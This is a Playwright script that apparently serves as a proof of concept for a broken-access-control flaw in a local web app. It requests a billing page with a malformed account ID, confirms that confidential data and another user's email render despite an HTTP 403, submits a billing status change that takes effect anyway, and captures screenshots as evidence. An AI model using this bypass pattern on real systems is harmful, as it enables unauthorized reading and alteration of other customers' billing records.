import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const output = process.env.OUTPUT_DIR;
const base = process.env.BASE_URL ?? 'http://127.0.0.1:5199';
if (!output) throw new Error('OUTPUT_DIR is required');
fs.mkdirSync(output, { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
});
const page = await context.newPage();

await page.goto(`${base}/login?returnUrl=%2Fworkspace`, { waitUntil: 'networkidle' });
await page.getByRole('heading', { name: 'Welcome back' }).waitFor();
await page.getByText('External Services').waitFor();
await page.screenshot({ path: path.join(output, '01-start.png'), fullPage: true });

const exploit = await page.goto(`${base}/accounts/not-a-guid/billing`, {
  waitUntil: 'networkidle',
});
if (exploit?.status() !== 403) throw new Error(`Expected HTTP 403, got ${exploit?.status()}`);
await page.getByRole('heading', { name: 'Platform Operations' }).waitFor();
await page.getByText('Quarterly margin adjustment — confidential').waitFor();
await page.getByText('external.user@example.net').waitFor();
await page.screenshot({ path: path.join(output, '02-exploit.png'), fullPage: true });

await page.locator('#status').fill('Payment hold requested');
const resultPromise = page.waitForResponse(
  response => response.url().endsWith('/accounts/not-a-guid/billing/status'));
await page.getByRole('button', { name: 'Save changes' }).click();
const result = await resultPromise;
if (result.status() !== 403) throw new Error(`Expected HTTP 403, got ${result.status()}`);
await page.getByText('Payment hold requested').first().waitFor();
await page.getByText('external.user@example.net').waitFor();
await page.screenshot({ path: path.join(output, '03-result.png'), fullPage: true });

fs.writeFileSync(path.join(output, 'final-url.txt'), `${page.url()}\n`);
fs.writeFileSync(path.join(output, 'final-page.html'), await page.content());
await browser.close();
